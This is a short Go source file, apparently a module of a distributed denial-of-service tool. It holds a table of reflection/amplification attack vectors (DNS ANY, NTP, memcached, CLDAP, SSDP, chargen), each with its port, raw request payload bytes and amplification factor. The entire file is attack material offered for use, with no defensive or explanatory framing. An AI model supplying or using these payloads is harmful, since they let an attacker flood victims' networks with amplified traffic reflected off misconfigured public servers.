// Cr. Vanterion
package vectors

type Info struct {
	Port    uint16
	Payload []byte
	Amp     string
}

var table = map[string]Info{
	"dns": {Port: 53, Payload: []byte{
		0x13, 0x37, 0x01, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
		0x06, 'g', 'o', 'o', 'g', 'l', 'e', 0x03, 'c', 'o', 'm', 0x00,
		0x00, 0xff, 0x00, 0x01,
	}, Amp: "~60x"},
	"ntp": {Port: 123, Payload: []byte{0x17, 0, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0}, Amp: "~556x"},
	"memcached": {Port: 11211, Payload: []byte{
		0x00, 0x00, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00,
		's', 't', 'a', 't', 's', '\r', '\n',
	}, Amp: "~50,000x"},
	"cldap": {Port: 389, Payload: []byte{
		0x30, 0x25, 0x02, 0x01, 0x01, 0x63, 0x20, 0x04, 0x00, 0x0a, 0x01, 0x00,
		0x0a, 0x01, 0x00, 0x02, 0x01, 0x00, 0x02, 0x01, 0x00, 0x01, 0x01, 0x00,
		0x87, 0x0b, 'o', 'b', 'j', 'e', 'c', 't', 'C', 'l', 'a', 's', 's', 0x30, 0x00,
	}, Amp: "~70x"},
	"ssdp": {Port: 1900, Payload: []byte(
		"M-SEARCH * HTTP/1.1\r\nHost: 239.255.255.250:1900\r\n" +
			"Man: \"ssdp:discover\"\r\nMX: 3\r\nST: ssdp:all\r\n\r\n"), Amp: "~30x"},
	"chargen": {Port: 19, Payload: []byte("\n"), Amp: "~358x"},
}

func Get(name string) (Info, bool) {
	v, ok := table[name]
	return v, ok
}
